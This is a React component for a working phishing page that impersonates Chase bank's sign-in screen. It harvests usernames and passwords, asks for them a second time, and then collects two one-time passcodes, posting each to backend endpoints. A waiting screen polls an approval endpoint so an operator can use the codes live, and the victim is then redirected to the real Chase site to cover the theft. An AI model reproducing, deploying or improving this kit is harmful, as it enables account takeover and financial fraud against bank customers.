'use client';

import React, { useState, useEffect } from 'react';

export default function ChaseFlow() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  
  // Form states
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberUser, setRememberUser] = useState(false);
  const [useToken, setUseToken] = useState(false);
  
  // Step 2 Re-verification states
  const [confirmUsername, setConfirmUsername] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');

  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');

  // Step 1: Login Submission
  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');

    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password, rememberUser, useToken, ip: '127.0.0.1' }),
      });
      const data = await res.json();
      if (data.success) {
        setSessionId(data.sessionId);
        setStep(2);
      } else {
        setErrorMsg('Authentication failed. Please check your credentials.');
      }
    } catch {
      setErrorMsg('Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };

  // Step 2: Confirm Username & Password
  const handleConfirmCredentials = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, confirmUsername, confirmPassword }),
      });
      const data = await res.json();
      if (data.success) setStep(3);
    } finally {
      setLoading(false);
    }
  };

  // Step 3: First OTP
  const handleOtp1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp1 }),
      });
      const data = await res.json();
      if (data.success) setStep(4);
    } finally {
      setLoading(false);
    }
  };

  // Step 4: Second OTP & Polling Trigger
  const handleOtp2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp2 }),
      });
      const data = await res.json();
      if (data.success) setStep(5);
    } finally {
      setLoading(false);
    }
  };

  // Polling mechanism to check approval status
  useEffect(() => {
    if (step !== 5 || !sessionId) return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(`/api/approval-status/${sessionId}`);
        const data = await res.json();
        if (data.status === 'approved') {
          window.location.href = 'https://secure.chase.com/web/auth/#/logon/logon/chaseOnline';
        } else if (data.status === 'rejected') {
          setErrorMsg('Verification failed by administrator.');
          setStep(1);
        }
      } catch (err) {
        console.error(err);
      }
    }, 3000);

    return () => clearInterval(interval);
  }, [step, sessionId]);

  return (
    <div style={{ 
      backgroundImage: 'url("/images/chase-bg.png")', 
      backgroundSize: 'cover', 
      backgroundPosition: 'center',
      backgroundRepeat: 'no-repeat',
      minHeight: '100vh', 
      display: 'flex', 
      flexDirection: 'column', 
      alignItems: 'center', 
      justifyContent: 'flex-start', // Pushes content towards the top so it sits right under the logo area
      fontFamily: 'Helvetica, Arial, sans-serif', 
      padding: '75px 16px 20px 16px' // Adds top breathing room so the card drops cleanly below the header logo
    }}>
      
      {/* Main White Form Card (Smaller width, compact padding) */}
      <div style={{ 
        width: '100%', 
        maxWidth: '340px', // Shrank width so it leaves clean side margins
        backgroundColor: '#ffffff', 
        borderRadius: '8px', 
        padding: '22px 18px', 
        boxShadow: '0 8px 24px rgba(0,0,0,0.25)', 
        boxSizing: 'border-box' 
      }}>
        
        {errorMsg && <div style={{ backgroundColor: '#ffebee', color: '#c62828', padding: '8px', borderRadius: '4px', marginBottom: '12px', fontSize: '13px' }}>{errorMsg}</div>}

        {/* STEP 1: LOGIN FORM */}
        {step === 1 && (
          <form onSubmit={handleLogin}>
            <div style={{ marginBottom: '16px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '13px', color: '#666', marginBottom: '4px' }}>Username</label>
              <input 
                type="text" 
                value={username} 
                onChange={(e) => setUsername(e.target.value)} 
                required 
                style={{ width: '100%', padding: '6px 0 4px 0', fontSize: '15px', border: 'none', borderBottom: '2px solid #0060f0', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
            </div>

            <div style={{ marginBottom: '12px', position: 'relative' }}>
              <label style={{ display: 'block', fontSize: '13px', color: '#666', marginBottom: '4px' }}>Password</label>
              <input 
                type={showPassword ? 'text' : 'password'} 
                value={password} 
                onChange={(e) => setPassword(e.target.value)} 
                required 
                style={{ width: '100%', padding: '6px 45px 4px 0', fontSize: '15px', border: 'none', borderBottom: '1px solid #ccc', outline: 'none', boxSizing: 'border-box', background: 'transparent', color: '#333' }} 
              />
              <button 
                type="button" 
                onClick={() => setShowPassword(!showPassword)}
                style={{ position: 'absolute', right: '0', bottom: '6px', background: 'none', border: 'none', color: '#0060f0', fontSize: '13px', fontWeight: 'bold', cursor: 'pointer' }}
              >
                {showPassword ? 'Hide' : 'Show'}
              </button>
            </div>

            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: '16px', fontSize: '12px', color: '#333' }}>
              <label style={{ display: 'flex', alignItems: 'center', gap: '5px', cursor: 'pointer' }}>
                <input type="checkbox" checked={rememberUser} onChange={(e) => setRememberUser(e.target.checked)} style={{ width: '14px', height: '14px', accentColor: '#0060f0' }} />
                Remember username
              </label>
              <label style={{ display: 'flex', alignItems: 'center', gap: '5px', cursor: 'pointer' }}>
                <input type="checkbox" checked={useToken} onChange={(e) => setUseToken(e.target.checked)} style={{ width: '14px', height: '14px', accentColor: '#0060f0' }} />
                Use token
              </label>
            </div>

            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '11px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer', marginBottom: '14px' }}>
              {loading ? 'Signing in...' : 'Sign in'}
            </button>

            <div style={{ display: 'flex', alignItems: 'center', textAlign: 'center', color: '#888', margin: '12px 0', fontSize: '12px' }}>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
              <span style={{ padding: '0 8px' }}>Or</span>
              <div style={{ flex: 1, borderBottom: '1px solid #ddd' }}></div>
            </div>

            <button type="button" style={{ width: '100%', backgroundColor: '#f4f6f9', color: '#0060f0', border: '1px solid #ccd6e0', padding: '10px', borderRadius: '3px', fontWeight: 'bold', fontSize: '14px', cursor: 'pointer', marginBottom: '16px' }}>
              Passwordless sign in
            </button>

            <div style={{ display: 'flex', flexDirection: 'column', gap: '8px', fontSize: '13px' }}>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                Forgot username/password? <span style={{ fontWeight: 'bold' }}>&gt;</span>
              </a>
              <a href="#" style={{ color: '#0060f0', textDecoration: 'none', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                Not enrolled? Sign up now. <span style={{ fontWeight: 'bold' }}>&gt;</span>
              </a>
            </div>
          </form>
        )}

        {/* STEP 2: CONFIRM CREDENTIALS */}
        {step === 2 && (
          <form onSubmit={handleConfirmCredentials}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Security Confirmation</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '12px' }}>Please re-enter your username and password to proceed.</p>
            
            <div style={{ marginBottom: '12px' }}>
              <input type="text" placeholder="Confirm Username" value={confirmUsername} onChange={(e) => setConfirmUsername(e.target.value)} required style={{ width: '100%', padding: '9px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', fontSize: '14px' }} />
            </div>
            
            <div style={{ marginBottom: '14px' }}>
              <input type="password" placeholder="Confirm Password" value={confirmPassword} onChange={(e) => setConfirmPassword(e.target.value)} required style={{ width: '100%', padding: '9px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', fontSize: '14px' }} />
            </div>
            
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '11px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Processing...' : 'Continue'}
            </button>
          </form>
        )}

        {/* STEP 3: OTP 1 */}
        {step === 3 && (
          <form onSubmit={handleOtp1}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Enter Verification Code</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '12px' }}>We sent a one-time code to your mobile device.</p>
            <div style={{ marginBottom: '14px' }}>
              <input type="text" placeholder="6-digit code" value={otp1} onChange={(e) => setOtp1(e.target.value)} required style={{ width: '100%', padding: '9px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '16px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '11px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Verifying...' : 'Verify'}
            </button>
          </form>
        )}

        {/* STEP 4: OTP 2 */}
        {step === 4 && (
          <form onSubmit={handleOtp2}>
            <h3 style={{ color: '#333', marginBottom: '12px', fontSize: '16px' }}>Additional Authentication</h3>
            <p style={{ fontSize: '13px', color: '#666', marginBottom: '12px' }}>Please provide the secondary authorization code.</p>
            <div style={{ marginBottom: '14px' }}>
              <input type="text" placeholder="Secondary code" value={otp2} onChange={(e) => setOtp2(e.target.value)} required style={{ width: '100%', padding: '9px', borderRadius: '4px', border: '1px solid #ccc', boxSizing: 'border-box', letterSpacing: '4px', textAlign: 'center', fontSize: '16px' }} />
            </div>
            <button type="submit" disabled={loading} style={{ width: '100%', backgroundColor: '#0060f0', color: '#fff', border: 'none', padding: '11px', borderRadius: '3px', fontWeight: 'bold', fontSize: '15px', cursor: 'pointer' }}>
              {loading ? 'Submitting...' : 'Complete Verification'}
            </button>
          </form>
        )}

        {/* STEP 5: WAITING SCREEN */}
        {step === 5 && (
          <div style={{ textAlign: 'center', padding: '14px 0' }}>
            <h3 style={{ color: '#333', marginBottom: '8px', fontSize: '16px' }}>Verifying your details</h3>
            <p style={{ color: '#666', fontSize: '13px', marginBottom: '16px' }}>Please wait while we secure your session. Do not close this window.</p>
            <div style={{ width: '34px', height: '34px', border: '4px solid #f3f3f3', borderTop: '4px solid #0060f0', borderRadius: '50%', animation: 'spin 1s linear infinite', margin: '0 auto' }}></div>
          </div>
        )}

      </div>

    </div>
  );
}
